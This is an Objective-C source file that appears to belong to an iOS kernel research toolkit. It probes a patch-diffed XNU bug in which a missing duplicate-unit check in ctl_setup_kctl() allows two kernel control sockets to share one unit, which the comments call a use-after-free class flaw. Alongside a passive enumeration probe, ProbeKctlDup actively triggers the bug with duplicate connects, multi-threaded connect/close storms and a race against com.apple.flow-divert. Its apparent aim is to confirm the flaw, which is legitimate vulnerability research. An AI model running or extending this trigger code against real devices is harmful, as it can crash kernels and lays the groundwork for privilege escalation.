// ProbeKctl.m
//
// iOS 27.3 kernel-control (PF_SYSTEM / SYSPROTO_CONTROL) probes.
//
// 27.3 XNU patch (com.apple.kernel, com.apple.kernel xnu-13432.62.1):
//   ctl_setup_kctl()  27.2 0xfffffff00a6e60d0 (319 insn)  ->  27.3 0xfffffff00a71b0bc (360 insn)
//   27.0.1 0xfffffff00a69ebc0 (319 insn) is the same vulnerable code as 27.2.
//
// In 27.0.1/27.2, after a legacy kctl->setup(&sa.sc_unit, &kcb->userdata) callback
// succeeds, the duplicate-unit check (kcb_find(kctl, sa.sc_unit)) is skipped.
// 27.3 adds, only for kctls with bind == NULL (legacy setup-only kctls):
//   for each existing kcb in kctl->kcb_head with kcb->sac.sc_unit == sa.sc_unit:
//       if (kctl->disconnect) kctl->disconnect(kctlref, sc_unit, new_kcb->userdata);
//       new_kcb->userdata = NULL; return EINVAL;
// (new basic block 0xfffffff00a71b2cc..0xfffffff00a71b358).
//
// On 27.0.1 this lets a second socket connect to the same (id, unit) while
// an existing ctl_cb with that unit is still linked (e.g. close/connect race on
// the in-process unit of com.apple.flow-divert, or a setup callback that
// returns a constant/fixed unit).  Two kernel control PCs with the same unit
// break the unit -> kcb lookup invariant used by kcb_find()/kcb_find_socket()
// (ctl_enqueuedata, etc.) and the kctl's own unit-keyed state -> UAF class.
//
// ProbeKctlInfo() : safe. Reads net.systm.kctl.reg_list, resolves names via
//                   CTLIOCGINFO, enumerates ids with unit 0 and the
//                   flow-divert in-process sentinel 0x0FFFFFFF.
// ProbeKctlDup()  : risky.
//   Phase A: sequential duplicate-unit test on every reachable kctl:
//            A = connect(id, in_unit) -> getsockname -> UA
//            B = connect(id, UA)      -> 27.0.1: dup setup-only kctl succeeds
//                                        27.3  : EINVAL
//   Phase B: if DUP-OK, multi-thread connect/close storm on that id/unit.
//   Phase C: com.apple.flow-divert close/connect race storm:
//            8 workers connect(0x0FFFFFFF), hold, close and publish their
//            assigned unit in a shared table; any two live sockets with the
//            same unit is a direct DUP observation of the missing 27.3 check.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/socket.h>
#import <sys/ioctl.h>
#import <sys/sysctl.h>
#import <sys/time.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"
#import "KctlNames.h"

#ifndef PF_SYSTEM
#define PF_SYSTEM 32
#endif
#ifndef AF_SYSTEM
#define AF_SYSTEM 32
#endif
#ifndef SYSPROTO_CONTROL
#define SYSPROTO_CONTROL 2
#endif
#ifndef AF_SYS_CONTROL
#define AF_SYS_CONTROL 2
#endif

#define P9_MAX_KCTL_NAME 96
#define P9_CTLIOCGINFO   0xC0644E03u  /* _IOWR('N', 3, struct ctl_info) */
#define P9_CTLIOCGCOUNT  0x40044E02u  /* _IOR('N', 2, int) */
#define P9_FD_SENTINEL   0x0FFFFFFFu  /* FLOW_DIVERT_IN_PROCESS_UNIT */

#define P9_FLAG_PRIV     0x01
#define P9_FLAG_ID_UNIT  0x02
#define P9_FLAG_STREAM   0x04
#define P9_FLAG_EXT      0x08
#define P9_FLAG_CRIT     0x10
#define P9_FLAG_SETUP    0x20

struct p9_sockaddr_ctl {
    uint8_t  sc_len;
    uint8_t  sc_family;
    uint16_t ss_sysaddr;
    uint32_t sc_id;
    uint32_t sc_unit;
    uint32_t sc_reserved[5];
};
_Static_assert(sizeof(struct p9_sockaddr_ctl) == 32, "sockaddr_ctl size");

struct p9_ctl_info {
    uint32_t ctl_id;
    char     ctl_name[P9_MAX_KCTL_NAME];
};
_Static_assert(sizeof(struct p9_ctl_info) == 100, "ctl_info size");

struct p9_xkctl_reg {
    uint32_t xkr_len;
    uint32_t xkr_kind;
    uint32_t xkr_id;
    uint32_t xkr_reg_unit;
    uint32_t xkr_flags;
    uint64_t xkr_kctlref;
    uint32_t xkr_recvbufsize;
    uint32_t xkr_sendbufsize;
    uint32_t xkr_lastunit;
    uint32_t xkr_pcbcount;
    uint64_t xkr_connect;
    uint64_t xkr_disconnect;
    uint64_t xkr_send;
    uint64_t xkr_send_list;
    uint64_t xkr_setopt;
    uint64_t xkr_getopt;
    uint64_t xkr_rcvd;
    char     xkr_name[P9_MAX_KCTL_NAME];
};
_Static_assert(sizeof(struct p9_xkctl_reg) == 200, "xkctl_reg size");

struct p9_name_ent {
    uint32_t id;
    char     name[P9_MAX_KCTL_NAME];
};

static double p9_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static void p9_write_last(NSString *s) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) return;
    NSString *p = [docs[0] stringByAppendingPathComponent:@"last_case.txt"];
    [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
}

static int p9_sock(void) {
    return socket(PF_SYSTEM, SOCK_DGRAM, SYSPROTO_CONTROL);
}

// returns fd>=0 on success; *out_unit = assigned sc_unit.
// kern_control only implements pru_peeraddr (getpeername), NOT getsockname:
// getsockname() returns EOPNOTSUPP on PF_SYSTEM/SYSPROTO_CONTROL sockets.
static int p9_connect_unit(uint32_t cid, uint32_t unit_in, uint32_t *out_unit, int *out_err) {
    int fd = p9_sock();
    if (fd < 0) {
        if (out_err) *out_err = errno;
        return -1;
    }
    struct p9_sockaddr_ctl sc;
    memset(&sc, 0, sizeof sc);
    sc.sc_len = sizeof sc;
    sc.sc_family = AF_SYSTEM;
    sc.ss_sysaddr = AF_SYS_CONTROL;
    sc.sc_id = cid;
    sc.sc_unit = unit_in;
    errno = 0;
    int r = connect(fd, (struct sockaddr *)&sc, sizeof sc);
    int ee = errno;
    if (r != 0) {
        if (out_err) *out_err = ee;
        close(fd);
        return -1;
    }
    struct p9_sockaddr_ctl got;
    socklen_t gl = sizeof got;
    memset(&got, 0, sizeof got);
    if (out_unit) {
        if (getpeername(fd, (struct sockaddr *)&got, &gl) == 0 && gl >= 16) {
            *out_unit = got.sc_unit;
        } else {
            *out_unit = 0xFFFFFFFEu;
        }
    }
    if (out_err) *out_err = 0;
    return fd;
}

static uint32_t p9_resolve(const char *name, int *out_err) {
    int fd = p9_sock();
    if (fd < 0) {
        if (out_err) *out_err = errno;
        return 0;
    }
    struct p9_ctl_info ci;
    memset(&ci, 0, sizeof ci);
    strncpy(ci.ctl_name, name, P9_MAX_KCTL_NAME - 1);
    errno = 0;
    int r = ioctl(fd, P9_CTLIOCGINFO, &ci);
    int ee = errno;
    close(fd);
    if (out_err) *out_err = ee;
    return (r == 0) ? ci.ctl_id : 0;
}

static int p9_fetch_reglist(uint8_t **out_buf, size_t *out_len, int *out_err) {
    size_t len = 0;
    errno = 0;
    int r = sysctlbyname("net.systm.kctl.reg_list", NULL, &len, NULL, 0);
    int ee = errno;
    if (out_err) *out_err = ee;
    if (r != 0 || len == 0 || len > (16u << 20)) {
        if (r == 0) { if (out_err) *out_err = EINVAL; }
        return -1;
    }
    size_t cap = len + 512;
    uint8_t *buf = (uint8_t *)malloc(cap);
    if (!buf) { if (out_err) *out_err = ENOMEM; return -1; }
    memset(buf, 0, cap);
    size_t got = cap;
    errno = 0;
    r = sysctlbyname("net.systm.kctl.reg_list", buf, &got, NULL, 0);
    ee = errno;
    if (out_err) *out_err = ee;
    if (r != 0) { free(buf); return -1; }
    *out_buf = buf;
    *out_len = got;
    return 0;
}

static int p9_parse_reglist(const uint8_t *buf, size_t len, struct p9_xkctl_reg *out, int max) {
    int n = 0;
    if (len < 64) return 0;
    size_t off = 32; // xsystmgen header
    while (off + sizeof(struct p9_xkctl_reg) <= len - 32 && n < max) {
        const struct p9_xkctl_reg *r = (const struct p9_xkctl_reg *)(buf + off);
        if (r->xkr_len < 128 || r->xkr_len > 0x400) break;
        if (r->xkr_id == 0 || r->xkr_id > 0x100000u) break;
        out[n++] = *r;
        if (r->xkr_len >= sizeof(struct p9_xkctl_reg)) {
            off += (r->xkr_len + 7u) & ~7u;
        } else {
            off += sizeof(struct p9_xkctl_reg);
        }
    }
    return n;
}

static void p9_flags_str(uint32_t fl, char *out, size_t outsz) {
    snprintf(out, outsz, "%s%s%s%s%s%s",
             (fl & P9_FLAG_PRIV)   ? "PRIV," : "",
             (fl & P9_FLAG_ID_UNIT)? "IDUNIT," : "",
             (fl & P9_FLAG_STREAM) ? "STREAM," : "",
             (fl & P9_FLAG_EXT)    ? "EXT," : "",
             (fl & P9_FLAG_CRIT)   ? "CRIT," : "",
             (fl & P9_FLAG_SETUP)  ? "SETUP," : "");
}

// ---------------------------------------------------------------------------
// Safe capability probe
// ---------------------------------------------------------------------------
void ProbeKctlInfo(void) {
    [[ProbeLog shared] log:@"kctl_info: start"];

    // 1) net.systm.kctl.reg_list
    uint8_t *raw = NULL;
    size_t rawlen = 0;
    int ee = 0;
    int fr = p9_fetch_reglist(&raw, &rawlen, &ee);
    if (fr == 0) {
        [[ProbeLog shared] log:@"kctl_info: reg_list sysctl ok len=%zu", rawlen];
        if (rawlen >= 64) {
            const uint32_t *h = (const uint32_t *)raw;
            const uint64_t *q = (const uint64_t *)(raw + 8);
            [[ProbeLog shared] log:@"kctl_info: hdr xg_len=%u count=%llu gen=%llu sogen=%llu",
                h[0], (unsigned long long)q[0], (unsigned long long)q[1], (unsigned long long)q[2]];
        }
        struct p9_xkctl_reg regs[512];
        int n = p9_parse_reglist(raw, rawlen, regs, 512);
        [[ProbeLog shared] log:@"kctl_info: reg_list parsed=%d (expect (len-64)/200=%zu)", n, rawlen >= 64 ? (rawlen - 64) / 200 : 0];
        if (n == 0 && rawlen >= 160) {
            [[ProbeLog shared] log:@"kctl_info: raw[32..160]=%02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x",
                raw[32],raw[33],raw[34],raw[35],raw[36],raw[37],raw[38],raw[39],raw[40],raw[41],raw[42],raw[43],raw[44],raw[45],raw[46],raw[47],
                raw[48],raw[49],raw[50],raw[51],raw[52],raw[53],raw[54],raw[55],raw[56],raw[57],raw[58],raw[59],raw[60],raw[61],raw[62],raw[63]];
        }
        for (int i = 0; i < n; i++) {
            char fl[64];
            p9_flags_str(regs[i].xkr_flags, fl, sizeof fl);
            [[ProbeLog shared] log:@"kctl_info: REG len=%u id=%u flags=0x%x[%s] regunit=%d pcbs=%u recv=%u send=%u name=\"%s\" cbs={conn=0x%llx disc=0x%llx send=0x%llx setopt=0x%llx getopt=0x%llx}",
                regs[i].xkr_len, regs[i].xkr_id, regs[i].xkr_flags, fl, (int)regs[i].xkr_reg_unit, regs[i].xkr_pcbcount,
                regs[i].xkr_recvbufsize, regs[i].xkr_sendbufsize, regs[i].xkr_name,
                (unsigned long long)regs[i].xkr_connect, (unsigned long long)regs[i].xkr_disconnect,
                (unsigned long long)regs[i].xkr_send, (unsigned long long)regs[i].xkr_setopt,
                (unsigned long long)regs[i].xkr_getopt];
        }
        free(raw);
    } else {
        [[ProbeLog shared] log:@"kctl_info: reg_list sysctl FAILED ret=%d errno=%d(%s)", fr, ee, strerror(ee)];
    }

    // 2) controller count via ioctl
    {
        int fd = p9_sock();
        if (fd >= 0) {
            int cnt = -1;
            errno = 0;
            int r = ioctl(fd, P9_CTLIOCGCOUNT, &cnt);
            [[ProbeLog shared] log:@"kctl_info: CTLIOCGCOUNT ret=%d errno=%d count=%d", r, errno, cnt];
            close(fd);
        } else {
            [[ProbeLog shared] log:@"kctl_info: socket(PF_SYSTEM) failed errno=%d(%s)", errno, strerror(errno)];
        }
    }

    // 3) name -> id via CTLIOCGINFO over candidate list
    static struct p9_name_ent nmap[256];
    int nmap_n = 0;
    int tried = 0, resolved = 0;
    for (int i = 0; i < kKctlNameCandidateCount; i++) {
        const char *nm = kKctlNameCandidates[i];
        int ie = 0;
        tried++;
        uint32_t cid = p9_resolve(nm, &ie);
        if (cid == 0) continue;
        resolved++;
        int seen = 0;
        for (int j = 0; j < nmap_n; j++) {
            if (nmap[j].id == cid) { seen = 1; break; }
        }
        if (seen) continue;
        if (nmap_n < 256) {
            nmap[nmap_n].id = cid;
            strncpy(nmap[nmap_n].name, nm, P9_MAX_KCTL_NAME - 1);
            nmap_n++;
        }
        [[ProbeLog shared] log:@"kctl_info: NAME id=%u name=\"%s\"", cid, nm];
    }
    [[ProbeLog shared] log:@"kctl_info: name sweep tried=%d resolved=%d unique_ids=%d", tried, resolved, nmap_n];

    // 4) id sweep with unit 0 and flow-divert in-process sentinel
    int hist0[160]; int histf[160];
    memset(hist0, 0, sizeof hist0); memset(histf, 0, sizeof histf);
    int reach0 = 0, reachf = 0;
    for (uint32_t id = 1; id <= 512; id++) {
        const uint32_t units[2] = { 0, P9_FD_SENTINEL };
        for (int k = 0; k < 2; k++) {
            uint32_t U = 0xFFFFFFFFu; int ce = 0;
            int fd = p9_connect_unit(id, units[k], &U, &ce);
            if (fd >= 0) {
                if (k == 0) reach0++; else reachf++;
                const char *nm = "?";
                for (int j = 0; j < nmap_n; j++) if (nmap[j].id == id) { nm = nmap[j].name; break; }
                [[ProbeLog shared] log:@"kctl_info: REACH id=%u in_unit=%#x assigned=%u name=\"%s\"", id, units[k], U, nm];
                close(fd);
            } else {
                int idx = (ce >= 0 && ce < 160) ? ce : 159;
                if (k == 0) hist0[idx]++; else histf[idx]++;
            }
        }
    }
    [[ProbeLog shared] log:@"kctl_info: sweep unit=0 reach=%d EPERM=%d ENOENT=%d EPROTOTYPE=%d EINVAL=%d EACCES=%d other=%d",
        reach0, hist0[EPERM], hist0[ENOENT], hist0[EPROTOTYPE], hist0[EINVAL], hist0[EACCES],
        (512 - reach0 - hist0[EPERM] - hist0[ENOENT] - hist0[EPROTOTYPE] - hist0[EINVAL] - hist0[EACCES])];
    [[ProbeLog shared] log:@"kctl_info: sweep unit=0x0FFFFFFF reach=%d EPERM=%d ENOENT=%d EPROTOTYPE=%d EINVAL=%d EACCES=%d other=%d",
        reachf, histf[EPERM], histf[ENOENT], histf[EPROTOTYPE], histf[EINVAL], histf[EACCES],
        (512 - reachf - histf[EPERM] - histf[ENOENT] - histf[EPROTOTYPE] - histf[EINVAL] - histf[EACCES])];

    // 5) explicit flow-divert check
    {
        int ie = 0;
        uint32_t fd_id = p9_resolve("com.apple.flow-divert", &ie);
        [[ProbeLog shared] log:@"kctl_info: flow-divert id resolve=%u errno=%d(%s)", fd_id, ie, strerror(ie)];
        if (fd_id) {
            uint32_t U = 0; int ce = 0;
            int fd = p9_connect_unit(fd_id, P9_FD_SENTINEL, &U, &ce);
            [[ProbeLog shared] log:@"kctl_info: flow-divert connect(0x0FFFFFFF) -> %s assigned=%u errno=%d(%s)",
                fd >= 0 ? "OK" : "FAIL", U, ce, strerror(ce)];
            if (fd >= 0) {
                uint32_t U2 = 0; int ce2 = 0;
                int fd2 = p9_connect_unit(fd_id, P9_FD_SENTINEL, &U2, &ce2);
                [[ProbeLog shared] log:@"kctl_info: flow-divert second connect -> %s assigned=%u errno=%d (distinct=%d)",
                    fd2 >= 0 ? "OK" : "FAIL", U2, ce2, (fd2 >= 0 && U2 != U)];
                if (fd2 >= 0) close(fd2);
                // third: explicit reuse of first unit
                uint32_t U3 = 0; int ce3 = 0;
                int fd3 = p9_connect_unit(fd_id, U, &U3, &ce3);
                [[ProbeLog shared] log:@"kctl_info: flow-divert connect(explicit unit=%u) -> %s assigned=%u errno=%d(%s)",
                    U, fd3 >= 0 ? "OK" : "FAIL", U3, ce3, strerror(ce3)];
                if (fd3 >= 0) close(fd3);
                close(fd);
            }
        }
    }
    [[ProbeLog shared] log:@"kctl_info: done"];
}

// ---------------------------------------------------------------------------
// Risky probe: duplicate-unit + close/connect race
// ---------------------------------------------------------------------------
#define P9_SCAN_IDS   512
#define P9_FD_WORKERS 8
#define P9_FD_SECS    18.0
#define P9_DUP_SECS   8.0

struct p9_target {
    uint32_t id;
    uint32_t in_unit;
    uint32_t assigned;
};

static atomic_int g_p9_stop;
static atomic_int g_p9_ok, g_p9_err;
static atomic_int g_p9_dup_open, g_p9_dup_strong, g_p9_dup_weak, g_p9_dup_log;
static pthread_mutex_t g_p9_mtx = PTHREAD_MUTEX_INITIALIZER;
// state: 0 = free, 1 = open (held, not yet closing), 2 = inside close() syscall,
//        3 = close() returned, slot not yet cleared (ordinary reuse is possible here)
struct p9_slot {
    atomic_int state;
    int fd;
    uint32_t unit;
    double conn_start;
    double conn_end;
    double close_start;
};
static struct p9_slot g_p9_slots[P9_FD_WORKERS];

struct p9_worker_arg { int idx; uint32_t fd_id; };

static void *p9_fd_worker(void *p) {
    struct p9_worker_arg *a = (struct p9_worker_arg *)p;
    int idx = a->idx;
    while (!atomic_load(&g_p9_stop)) {
        int ce = 0; uint32_t U = 0;
        double tc0 = p9_now();
        int fd = p9_connect_unit(a->fd_id, P9_FD_SENTINEL, &U, &ce);
        double tc1 = p9_now();
        if (fd < 0) {
            atomic_fetch_add(&g_p9_err, 1);
            continue;
        }
        atomic_fetch_add(&g_p9_ok, 1);
        // cls: 1 = same unit while the other socket is still OPEN (unit should not
        //          be free at all -> strongest anomaly)
        //      2 = other fd is inside close() and this connect started after the
        //          other close started (whole socket()+connect() inside close window)
        //      3 = other fd is inside close(), connect started before it (weaker)
        //      0 = none.  state==3 collisions are ignored (legit post-close reuse).
        int cls = 0;
        int other_fd = -1; uint32_t other_unit = 0;
        double c0_us = 0, c1_us = 0, chk_us = 0;
        pthread_mutex_lock(&g_p9_mtx);
        if (U < 0xFFFFFFFEu) {
            double tn = p9_now();
            for (int j = 0; j < P9_FD_WORKERS; j++) {
                if (j == idx) continue;
                int st = atomic_load(&g_p9_slots[j].state);
                if (st != 1 && st != 2) continue;
                if (g_p9_slots[j].unit != U) continue;
                if (st == 1) {
                    cls = 1; other_fd = g_p9_slots[j].fd; other_unit = U;
                    c0_us = c1_us = chk_us = 0;
                    break;
                }
                int c = (tc0 > g_p9_slots[j].close_start) ? 2 : 3;
                if (cls == 0 || c < cls) {
                    double cs = g_p9_slots[j].close_start;
                    cls = c;
                    other_fd = g_p9_slots[j].fd; other_unit = U;
                    c0_us = (tc0 - cs) * 1e6;
                    c1_us = (tc1 - cs) * 1e6;
                    chk_us = (tn - cs) * 1e6;
                }
            }
        }
        atomic_store(&g_p9_slots[idx].state, 1);
        g_p9_slots[idx].fd = fd; g_p9_slots[idx].unit = U;
        g_p9_slots[idx].conn_start = tc0; g_p9_slots[idx].conn_end = tc1;
        g_p9_slots[idx].close_start = 0;
        pthread_mutex_unlock(&g_p9_mtx);

        if (cls != 0) {
            if (cls == 1) atomic_fetch_add(&g_p9_dup_open, 1);
            else if (cls == 2) atomic_fetch_add(&g_p9_dup_strong, 1);
            else atomic_fetch_add(&g_p9_dup_weak, 1);
            int dl = atomic_fetch_add(&g_p9_dup_log, 1);
            if (dl < 24) {
                [[ProbeLog shared] log:@"kctl_dup: DUP[%s] unit=%u newfd=%d oldfd=%d conn_start=%+.1fus conn_end=%+.1fus check=%+.1fus after_old_close_start",
                    cls == 1 ? "OTHER-OPEN" : (cls == 2 ? "STRONG-IN-CLOSE" : "WEAK-IN-CLOSE"),
                    other_unit, fd, other_fd, c0_us, c1_us, chk_us];
            }
        }

        usleep((useconds_t)(1 + (rand() % 60)));

        pthread_mutex_lock(&g_p9_mtx);
        g_p9_slots[idx].close_start = p9_now();
        atomic_store(&g_p9_slots[idx].state, 2);
        pthread_mutex_unlock(&g_p9_mtx);

        close(fd);

        // Mark close returned *before* taking the mutex: a concurrent connect that
        // sees state 3 may be ordinary post-close unit reuse and must not count.
        atomic_store(&g_p9_slots[idx].state, 3);

        pthread_mutex_lock(&g_p9_mtx);
        atomic_store(&g_p9_slots[idx].state, 0);
        g_p9_slots[idx].fd = -1; g_p9_slots[idx].unit = 0; g_p9_slots[idx].close_start = 0;
        pthread_mutex_unlock(&g_p9_mtx);
    }
    return NULL;
}

struct p9_dup_arg { uint32_t id; uint32_t in_unit; uint32_t dup_unit; int close_first_dup; };
static atomic_int g_p9d_ok, g_p9d_dup_ok, g_p9d_fail;

static void *p9_dup_worker(void *p) {
    struct p9_dup_arg da = *(struct p9_dup_arg *)p;
    struct p9_dup_arg *a = &da;
    free(p);
    while (!atomic_load(&g_p9_stop)) {
        int e1 = 0, e2 = 0; uint32_t U1 = 0, U2 = 0;
        int A = p9_connect_unit(a->id, a->in_unit, &U1, &e1);
        if (A < 0) { atomic_fetch_add(&g_p9d_fail, 1); continue; }
        atomic_fetch_add(&g_p9d_ok, 1);
        // B uses the unit the kernel assigned to A (or the fixed dup unit)
        uint32_t wantB = (a->dup_unit != 0xFFFFFFFFu) ? a->dup_unit : U1;
        int B = p9_connect_unit(a->id, wantB, &U2, &e2);
        if (B >= 0) {
            atomic_fetch_add(&g_p9d_dup_ok, 1);
            char buf[16]; memset(buf, 0x41, sizeof buf);
            (void)send(A, buf, sizeof buf, 0);
            (void)send(B, buf, sizeof buf, 0);
            if (a->close_first_dup) { close(B); close(A); } else { close(A); close(B); }
        } else {
            atomic_fetch_add(&g_p9d_fail, 1);
            close(A);
        }
    }
    return NULL;
}

void ProbeKctlDup(void) {
    [[ProbeLog shared] log:@"kctl_dup: start"];
    p9_write_last(@"kctl_dup: begin");

    // 0) reg_list for names/flags (best effort)
    static struct p9_xkctl_reg regs[256];
    int nregs = 0;
    uint8_t *raw = NULL; size_t rawlen = 0; int ee = 0;
    if (p9_fetch_reglist(&raw, &rawlen, &ee) == 0) {
        nregs = p9_parse_reglist(raw, rawlen, regs, 256);
        [[ProbeLog shared] log:@"kctl_dup: reg_list entries=%d len=%zu", nregs, rawlen];
        free(raw);
    } else {
        [[ProbeLog shared] log:@"kctl_dup: reg_list unavailable errno=%d(%s)", ee, strerror(ee)];
    }
    static struct p9_name_ent nmap[256];
    int nmap_n = 0;
    for (int i = 0; i < kKctlNameCandidateCount; i++) {
        int ie = 0;
        uint32_t cid = p9_resolve(kKctlNameCandidates[i], &ie);
        if (!cid) continue;
        int seen = 0;
        for (int j = 0; j < nmap_n; j++) if (nmap[j].id == cid) { seen = 1; break; }
        if (!seen && nmap_n < 256) {
            nmap[nmap_n].id = cid;
            strncpy(nmap[nmap_n].name, kKctlNameCandidates[i], P9_MAX_KCTL_NAME - 1);
            nmap_n++;
        }
    }
    [[ProbeLog shared] log:@"kctl_dup: nmap=%d", nmap_n];

    // 1) reachable targets (unit 0 and sentinel)
    struct p9_target tg[64];
    int ntg = 0, fd_id = 0;
    for (uint32_t id = 1; id <= P9_SCAN_IDS && ntg < 64; id++) {
        const uint32_t units[2] = { 0, P9_FD_SENTINEL };
        for (int k = 0; k < 2; k++) {
            int ce = 0; uint32_t U = 0;
            int fd = p9_connect_unit(id, units[k], &U, &ce);
            if (fd >= 0) {
                close(fd);
                tg[ntg].id = id; tg[ntg].in_unit = units[k]; tg[ntg].assigned = U; ntg++;
                if (units[k] == P9_FD_SENTINEL && fd_id == 0) fd_id = (int)id;
            }
        }
    }
    [[ProbeLog shared] log:@"kctl_dup: reachable targets=%d flow_divert_id(by sentinel)=%d", ntg, fd_id];
    for (int i = 0; i < ntg; i++) {
        const char *nm = "?";
        for (int j = 0; j < nmap_n; j++) if (nmap[j].id == tg[i].id) { nm = nmap[j].name; break; }
        [[ProbeLog shared] log:@"kctl_dup: target id=%u in_unit=%#x assigned=%u name=\"%s\"", tg[i].id, tg[i].in_unit, tg[i].assigned, nm];
    }

    // explicit flow-divert resolution
    {
        int ie = 0;
        uint32_t r = p9_resolve("com.apple.flow-divert", &ie);
        if (r) fd_id = (int)r;
        [[ProbeLog shared] log:@"kctl_dup: flow_divert_id final=%d", fd_id];
    }

    // 2) Phase A: sequential duplicate-unit test
    int dup_hits = 0;
    struct p9_target dups[8];
    for (int i = 0; i < ntg; i++) {
        uint32_t id = tg[i].id, inu = tg[i].in_unit;
        int eA = 0, eB = 0, eC = 0;
        uint32_t UA = 0, UB = 0, UC = 0;
        int A = p9_connect_unit(id, inu, &UA, &eA);
        if (A < 0) {
            [[ProbeLog shared] log:@"kctl_dup: id=%u in=%#x A connect failed errno=%d", id, inu, eA];
            continue;
        }
        int B = p9_connect_unit(id, UA, &UB, &eB);
        [[ProbeLog shared] log:@"kctl_dup: id=%u in=%#x A_unit=%u | B(unit=A_unit) -> %s B_unit=%u errno=%d(%s)",
            id, inu, UA, B >= 0 ? "OK" : "FAIL", UB, eB, strerror(eB)];
        if (B >= 0) {
            dup_hits++;
            if (dup_hits <= 8) { dups[dup_hits - 1].id = id; dups[dup_hits - 1].in_unit = inu; dups[dup_hits - 1].assigned = UA; }
            [[ProbeLog shared] log:@"kctl_dup: DUP-OK id=%u in_unit=%#x unit=%u (27.0.1 vulnerable legacy-setup duplicate unit)", id, inu, UA];
            close(B);
        }
        // C: second fresh connect with the same input unit
        int C = p9_connect_unit(id, inu, &UC, &eC);
        if (C >= 0) {
            if (UC == UA && UC != 0 && B >= 0) { /* already counted */ }
            else if (UC == UA && inu != 0) {
                [[ProbeLog shared] log:@"kctl_dup: DUP-AUTO id=%u in_unit=%#x same_unit=%u", id, inu, UC];
            }
            close(C);
        }
        close(A);
    }
    [[ProbeLog shared] log:@"kctl_dup: phaseA done targets=%d dup_ok=%d", ntg, dup_hits];

    // 3) Phase B: stress any deterministic dup target
    if (dup_hits > 0) {
        p9_write_last(@"kctl_dup: phaseB dup stress");
        for (int d = 0; d < dup_hits && d < 2; d++) {
            struct p9_dup_arg da;
            da.id = dups[d].id; da.in_unit = dups[d].in_unit;
            da.dup_unit = 0xFFFFFFFFu; /* use the unit assigned to fresh socket A */
            da.close_first_dup = (d & 1);
            [[ProbeLog shared] log:@"kctl_dup: phaseB stress id=%u in=%#x (first assigned was %u) for %.0fs",
                da.id, da.in_unit, dups[d].assigned, P9_DUP_SECS];
            atomic_store(&g_p9_stop, 0);
            atomic_store(&g_p9d_ok, 0); atomic_store(&g_p9d_dup_ok, 0); atomic_store(&g_p9d_fail, 0);
            pthread_t th[4]; int nth = 0;
            for (int t = 0; t < 4; t++) {
                struct p9_dup_arg *pa = (struct p9_dup_arg *)malloc(sizeof *pa);
                *pa = da;
                if (pthread_create(&th[nth], NULL, p9_dup_worker, pa) == 0) nth++;
                else free(pa);
            }
            double t0 = p9_now();
            while (p9_now() - t0 < P9_DUP_SECS) usleep(200000);
            atomic_store(&g_p9_stop, 1);
            for (int t = 0; t < nth; t++) pthread_join(th[t], NULL);
            [[ProbeLog shared] log:@"kctl_dup: phaseB done id=%u A_ok=%d B_dup_ok=%d fail=%d",
                da.id, atomic_load(&g_p9d_ok), atomic_load(&g_p9d_dup_ok), atomic_load(&g_p9d_fail)];
            p9_write_last(@"kctl_dup: phaseB round done");
        }
    } else {
        [[ProbeLog shared] log:@"kctl_dup: phaseB skipped (no deterministic dup target)"];
    }

    // 4) Phase C: flow-divert close/connect race (sentinel units)
    if (fd_id > 0) {
        p9_write_last(@"kctl_dup: phaseC flow-divert race");
        for (int j = 0; j < P9_FD_WORKERS; j++) {
            atomic_store(&g_p9_slots[j].state, 0);
            g_p9_slots[j].fd = -1; g_p9_slots[j].unit = 0; g_p9_slots[j].close_start = 0;
            g_p9_slots[j].conn_start = 0; g_p9_slots[j].conn_end = 0;
        }
        atomic_store(&g_p9_stop, 0);
        atomic_store(&g_p9_ok, 0); atomic_store(&g_p9_err, 0);
        atomic_store(&g_p9_dup_open, 0); atomic_store(&g_p9_dup_strong, 0);
        atomic_store(&g_p9_dup_weak, 0); atomic_store(&g_p9_dup_log, 0);
        pthread_t th[P9_FD_WORKERS]; int nth = 0;
        struct p9_worker_arg args[P9_FD_WORKERS];
        for (int j = 0; j < P9_FD_WORKERS; j++) {
            args[j].idx = j; args[j].fd_id = (uint32_t)fd_id;
            if (pthread_create(&th[nth], NULL, p9_fd_worker, &args[j]) == 0) nth++;
        }
        [[ProbeLog shared] log:@"kctl_dup: phaseC workers=%d id=%d sentinel=%#x max=%.0fs",
            nth, fd_id, P9_FD_SENTINEL, P9_FD_SECS];
        double t0 = p9_now(), tlast = t0;
        while (p9_now() - t0 < P9_FD_SECS) {
            usleep(200000);
            double tl = p9_now();
            if (tl - tlast >= 4.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"kctl_dup: phaseC t=%.0fs ok=%d err=%d dup_open=%d dup_strong=%d dup_weak=%d",
                    tl - t0, atomic_load(&g_p9_ok), atomic_load(&g_p9_err),
                    atomic_load(&g_p9_dup_open), atomic_load(&g_p9_dup_strong), atomic_load(&g_p9_dup_weak)];
            }
        }
        atomic_store(&g_p9_stop, 1);
        for (int j = 0; j < nth; j++) pthread_join(th[j], NULL);
        [[ProbeLog shared] log:@"kctl_dup: phaseC done ok=%d err=%d dup_open=%d dup_strong=%d dup_weak=%d",
            atomic_load(&g_p9_ok), atomic_load(&g_p9_err),
            atomic_load(&g_p9_dup_open), atomic_load(&g_p9_dup_strong), atomic_load(&g_p9_dup_weak)];
    } else {
        [[ProbeLog shared] log:@"kctl_dup: phaseC skipped (flow-divert id unresolved)"];
    }

    p9_write_last(@"kctl_dup: done");
    [[ProbeLog shared] log:@"kctl_dup: done"];
}
